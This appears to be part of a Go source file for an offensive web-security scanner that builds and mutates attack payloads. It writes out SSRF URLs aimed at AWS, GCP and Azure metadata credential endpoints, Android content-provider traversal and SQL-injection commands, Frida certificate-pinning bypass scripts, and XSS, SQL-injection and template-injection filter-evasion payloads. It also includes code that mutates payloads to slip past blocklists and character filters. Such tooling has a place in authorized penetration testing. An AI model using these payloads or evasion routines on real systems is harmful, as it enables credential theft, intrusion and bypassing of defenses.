		add(fmt.Sprintf(`{"mode":"toctou_idempotency","concurrency":12,"idempotency_key":"idem-%s","action":"redeem_or_transfer"}`, nonce), "race_toctou_idempotency_collision", "concurrency")
		add(fmt.Sprintf(`{"mode":"state_transition_window","concurrency":10,"nonce":%q,"sequence":["prepare","commit","verify"]}`, nonce), "race_state_transition_window", "concurrency")
	case "cloud_metadata", "cloud":
		add("http://169.254.169.254/latest/meta-data/iam/security-credentials/", "aws_imdsv1_role_list", "cloud")
		add("http://[::ffff:169.254.169.254]/latest/meta-data/iam/security-credentials/", "aws_imds_ipv6_mapped", "cloud")
		add("http://0xa9fea9fe/latest/meta-data/iam/security-credentials/", "aws_imds_hex_ip", "cloud")
		add("http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/", "gcp_metadata_sa_list", "cloud")
		add("http://169.254.169.254/metadata/instance?api-version=2021-02-01", "azure_imds_instance", "cloud")
	case "k8s_rbac", "k8s":
		add(`{"apiVersion":"authorization.k8s.io/v1","kind":"SelfSubjectAccessReview","spec":{"resourceAttributes":{"verb":"*","resource":"*"}}}`, "k8s_self_subject_access_review", "k8s")
		add("GET /_ping HTTP/1.1\r\nHost: localhost\r\n\r\n", "docker_sock_readonly_ping", "container")
	case "cicd":
		add(`${{ github.event.issue.title }}`, "gha_untrusted_issue_title_expr", "yaml")
		add("pull_request_target + actions/checkout ref=github.event.pull_request.head.sha", "gha_pwn_request_pattern", "yaml")
	case "firebase_baas", "firebase":
		add("/.json?shallow=true", "firebase_rtdb_shallow_readonly", "baas")
		add("/rest/v1/?apikey=", "supabase_openapi_rls_probe", "baas")
	case "android_intent":
		intentURL := "https://example.invalid/" + nonce
		if cbBase != "" {
			intentURL = cbBase + "/" + nonce
		}
		add(`adb shell am start -n "<pkg>/<exported_activity>" --es url "`+intentURL+`"`, "android_intent_url_extra", "adb")
		add(`intent://open#Intent;scheme=app;S.url=`+intentURL+`;end`, "android_intent_uri_scheme", "uri")
	case "android_provider":
		add(`adb shell content query --uri "content://<authority>/%2e%2e%2fshared_prefs"`, "android_provider_traversal", "adb")
		add(`adb shell content query --uri "content://<authority>/items" --projection "* FROM sqlite_master--"`, "android_provider_sqli_projection", "adb")
	case "android_webview":
		wvHost := "<allow_host>.evil.example"
		if cbHost != "" {
			wvHost = "<allow_host>." + cbHost
		}
		add(`file:///data/data/<pkg>/shared_prefs/`, "android_webview_file_access_probe", "webview")
		add(`https://`+wvHost+`/`+nonce, "android_webview_origin_suffix_bypass", "webview")
	case "android_frida":
		add(`Java.perform(function(){var T=Java.use('com.android.org.conscrypt.TrustManagerImpl');T.verifyChain.implementation=function(a){return a;};});`, "frida_trustmanager_pinning_bypass", "frida")
		add(`Java.perform(function(){var C=Java.use('okhttp3.CertificatePinner');C.check.overload('java.lang.String','java.util.List').implementation=function(){};});`, "frida_okhttp3_pinning_bypass", "frida")
	}
	// Inject constraint-resilient alternate syntax vectors for core web/template/SQL classes
	// without colliding with primary switch cases above.
	switch cls {
	case "xss":
		add(`"><details/open/ontoggle=confirm(1)>`, "html_details_slash_ontoggle", "html")
		add(`"><svg><animate onbegin=confirm(1) attributeName=x dur=1s>`, "svg_animate_onbegin", "html")
		add(`<button popovertarget=x>x</button><div popover id=x onbeforetoggle=confirm(1)>`, "html5_popover_beforetoggle", "html")
		add(`"><img src=x onerror=alert`+"`"+nonce+"`"+`>`, "noparen_backtick_template_call", "html")
		add(`throw/**/onerror=alert,'`+nonce+`'`, "js_throw_onerror_noparen", "js")
		add(`Reflect.apply(confirm,null,[1])`, "js_reflect_apply_obfuscated", "js")
		add(`<form id=x><input name=y></form>`, "dom_clobber_gadget_probe", "csp")
	case "sqli":
		add(`1/**/OR/**/1=1`, "sqli_comment_spaceless", "sql")
		add(`1%0aOR%0a1=1`, "sqli_newline_spaceless", "sql")
		add(`0/**/UNION/**/ALL/**/SELECT/**/1,2,3`, "sqli_union_comment_spaceless", "sql")
		add(`1 AND (SELECT CASE WHEN (1=1) THEN 1 ELSE 1/0 END)=1`, "sqli_error_case_oracle", "sql")
	case "ssti":
		add(`{{lipsum|attr('\x5f\x5fglobals\x5f\x5f')}}`, "jinja_attr_hex_underscore_bypass", "template")
		add(`{{request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')}}`, "jinja_attr_nodot_nobrack", "template")
		add(`__${T(java.lang.Runtime)}__::.x`, "spring_spel_path_eval", "template")
	}
	return filterAdaptiveByConstraints(out, spec)
}

func filterAdaptiveByConstraints(in []AdaptiveCandidate, spec AdaptiveSpec) []AdaptiveCandidate {
	if len(in) == 0 {
		return in
	}
	var blocked []string
	for _, b := range spec.BlockedTokens {
		lb := strings.ToLower(strings.TrimSpace(b))
		if lb == "" || lb == "baseline" || lb == "post_form" || lb == "post_json" || lb == "json_unicode" {
			continue
		}
		blocked = append(blocked, lb)
	}
	// When SurvivingChars was measured from reflection output (subset of metacharacters),
	// track which metacharacters were stripped so incompatible payloads are flagged & demoted.
	survSet := strings.TrimSpace(spec.SurvivingChars)
	checkSurv := survSet != ""
	trackedMetachars := []byte{'"', '\'', '<', '>', '`', '(', ')'}
	strippedMetachars := make([]byte, 0, len(trackedMetachars))
	if checkSurv {
		for _, ch := range trackedMetachars {
			if strings.IndexByte(survSet, ch) < 0 {
				strippedMetachars = append(strippedMetachars, ch)
			}
		}
	}

	for i := range in {
		lowP := strings.ToLower(in[i].Payload)
		clean := true
		for _, bt := range blocked {
			if strings.Contains(lowP, bt) {
				clean = false
				break
			}
		}
		if clean && checkSurv && len(strippedMetachars) > 0 && in[i].Context != "json" && in[i].Context != "header" && in[i].Context != "adb" && in[i].Context != "frida" {
			for _, missing := range strippedMetachars {
				if strings.IndexByte(in[i].Payload, missing) >= 0 {
					// Escaped forms (\u003c / &#x3c;) do not contain raw metacharacters and still satisfy survival.
					clean = false
					break
				}
			}
		}
		in[i].ConstraintsMet = clean
	}
	sort.SliceStable(in, func(i, j int) bool {
		if in[i].ConstraintsMet != in[j].ConstraintsMet {
			return in[i].ConstraintsMet
		}
		return false
	})
	return in
}

func replaceCaseInsensitiveNested(raw, token string) (string, bool) {
	lowRaw := strings.ToLower(raw)
	lowTok := strings.ToLower(token)
	if lowTok == "" || !strings.Contains(lowRaw, lowTok) {
		return raw, false
	}
	var sb strings.Builder
	sb.Grow(len(raw) + len(token)*2)
	pos := 0
	for {
		idx := strings.Index(lowRaw[pos:], lowTok)
		if idx < 0 {
			sb.WriteString(raw[pos:])
			break
		}
		matchStart := pos + idx
		matchEnd := matchStart + len(lowTok)
		sb.WriteString(raw[pos:matchStart])
		matched := raw[matchStart:matchEnd]
		mid := len(matched) / 2
		sb.WriteString(matched[:mid])
		sb.WriteString(matched)
		sb.WriteString(matched[mid:])
		pos = matchEnd
	}
	return sb.String(), true
}

// MutateForConstraints procedurally generates constraint-adapted variations (delimiter swaps,
// whitespace swaps, nested strip-filter bypasses, Unicode/entity/backslash encodings, and
// framing-specific transforms) from any caller-supplied raw payload list without needing
// external static files.
func MutateForConstraints(rawPayloads []string, spec AdaptiveSpec) []AdaptiveCandidate {
	var out []AdaptiveCandidate
	seen := map[string]bool{}
	add := func(p, tech string) {
		p = strings.TrimSpace(p)
		if p == "" || seen[p] {
			return
		}
		seen[p] = true
		out = append(out, AdaptiveCandidate{
			Payload:   p,
			Technique: tech,
			Context:   spec.Context,
		})
	}
	surv := strings.TrimSpace(spec.SurvivingChars)
	hasChar := func(ch byte) bool {
		return surv == "" || strings.IndexByte(surv, ch) >= 0
	}
	isBlocked := func(tok string) bool {
		lt := strings.ToLower(tok)
		for _, bt := range spec.BlockedTokens {
			if strings.ToLower(strings.TrimSpace(bt)) == lt {
				return true
			}
		}
		return false
	}

	tracks := SelectAdaptiveTransformTracks(spec.BlockedTokens, spec.SurvivingChars, spec.VulnClass)
	for _, raw := range rawPayloads {
		raw = strings.TrimSpace(raw)
		if raw == "" {
			continue
		}
		add(raw, "custom_raw")
		// Procedural whitespace & nested-strip mutations
		if strings.Contains(raw, " ") {
			add(strings.ReplaceAll(raw, " ", "/**/"), "procedural_comment_ws")
			add(strings.ReplaceAll(raw, " ", "%09"), "procedural_tab_ws")
			add(strings.ReplaceAll(raw, " ", "/"), "procedural_slash_ws")
		}
		// Delimiter-survival swaps driven by SurvivingChars / BlockedTokens
		if (!hasChar('"') || isBlocked(`"`)) && hasChar('\'') && strings.Contains(raw, `"`) {
			add(strings.ReplaceAll(raw, `"`, `'`), "procedural_dq_to_sq")
		}
		if (!hasChar('\'') || isBlocked(`'`)) && hasChar('"') && strings.Contains(raw, `'`) {
			add(strings.ReplaceAll(raw, `'`, `"`), "procedural_sq_to_dq")
		}
		if (!hasChar('(') || !hasChar(')') || isBlocked("(") || isBlocked(")")) && hasChar('`') && strings.ContainsAny(raw, "()") {
			noParen := strings.ReplaceAll(strings.ReplaceAll(raw, "(", "`"), ")", "`")
			add(noParen, "procedural_noparen_backtick")
		}
		if !hasChar('<') || !hasChar('>') || isBlocked("<") || isBlocked("<script>") {
			if enc := TransformWebPayload(raw, "json_unicode"); enc != "" && enc != raw {
				add(enc, "procedural_surv_json_unicode")
			}
			if enc := TransformWebPayload(raw, "html_entity"); enc != "" && enc != raw {
				add(enc, "procedural_surv_html_entity")
			}
		}
		for _, bt := range spec.BlockedTokens {
			bt = strings.TrimSpace(bt)
			if len(bt) >= 3 {
				if nested, ok := replaceCaseInsensitiveNested(raw, bt); ok {
					add(nested, "procedural_nested_strip_evasion")
				}
			}
		}
		for _, fr := range spec.SurvivingFramings {
			switch strings.ToLower(strings.TrimSpace(fr)) {
			case "json":
				if enc := TransformWebPayload(raw, "json_unicode"); enc != "" && enc != raw {
					add(enc, "procedural_framing_json_unicode")
				}
			case "xml":
				if enc := TransformWebPayload(raw, "xml_entity_hex"); enc != "" && enc != raw {
					add(enc, "procedural_framing_xml_entity")
				}
			case "form", "hpp":
				if enc := TransformWebPayload(raw, "double_url"); enc != "" && enc != raw {
					add(enc, "procedural_framing_double_url")
				}
			case "path_param":
				if enc := TransformWebPayload(raw, "path_semicolon"); enc != "" && enc != raw {
					add(enc, "procedural_framing_path_semicolon")
				}
			}
		}
		for _, seq := range tracks {
			enc := TransformWebPayload(raw, seq...)
			if enc != "" && enc != raw {
				add(enc, "procedural_enc_"+strings.Join(seq, "+"))
			}
		}
	}
	return filterAdaptiveByConstraints(out, spec)
}

// ExtractInlinePayloadsFromPATT optionally extracts executable code-block and Intruder
// lines from in-memory PayloadsAllTheThings search hits as AdaptiveCandidates.
// Prefers full PATTChunk.Content (via PATTHit.Content) and falls back to Snippet when unset.
// Returns nil safely when hits is empty (zero hard dependency on PATT).
func ExtractInlinePayloadsFromPATT(hits []PATTHit, maxPerHit int) []AdaptiveCandidate {
	if len(hits) == 0 {
		return nil
	}
	if maxPerHit <= 0 {
		maxPerHit = 3
	}
	var out []AdaptiveCandidate
	seen := map[string]bool{}
	for _, h := range hits {
		added := 0
		src := h.Content
		if strings.TrimSpace(src) == "" {
			src = h.Snippet
		}
		lines := strings.Split(strings.ReplaceAll(src, "\r\n", "\n"), "\n")
		inFence := false
		for _, line := range lines {
			tr := strings.TrimSpace(line)
			if strings.HasPrefix(tr, "```") || strings.HasPrefix(tr, "~~~") {
				inFence = !inFence
				continue
			}
			if tr == "" || tr == "..." || strings.HasPrefix(tr, "#") || strings.HasPrefix(tr, "- ") || strings.HasPrefix(tr, "* ") {
				continue
			}
			if !h.IsWordlist && !inFence && !strings.ContainsAny(tr, "<>{}$'\"=()/;") {
				continue
			}
			if seen[tr] {
				continue
			}
			seen[tr] = true
			out = append(out, AdaptiveCandidate{
				Payload:        tr,
				Technique:      "patt_extracted:" + h.Slug,
				Context:        h.Category,
				ConstraintsMet: true,
			})
			added++
			if added >= maxPerHit {
				break
			}
		}
	}
	return out
}

func deriveArithmeticFactors(nonce string) (int, int) {
	a, b := 313, 419
	for i := 0; i < len(nonce); i++ {
		if i%2 == 0 {
			a += int(nonce[i])
		} else {
			b += int(nonce[i])
		}
	}
	return a, b
}

func parseCSPDirectives(cspHeader string) map[string]string {
	out := map[string]string{}
	for _, seg := range strings.Split(strings.ToLower(cspHeader), ";") {
		seg = strings.TrimSpace(seg)
		if seg == "" {
			continue
		}
		parts := strings.Fields(seg)
		if len(parts) == 0 {
			continue
		}
		out[parts[0]] = strings.Join(parts[1:], " ")
	}
	return out
}
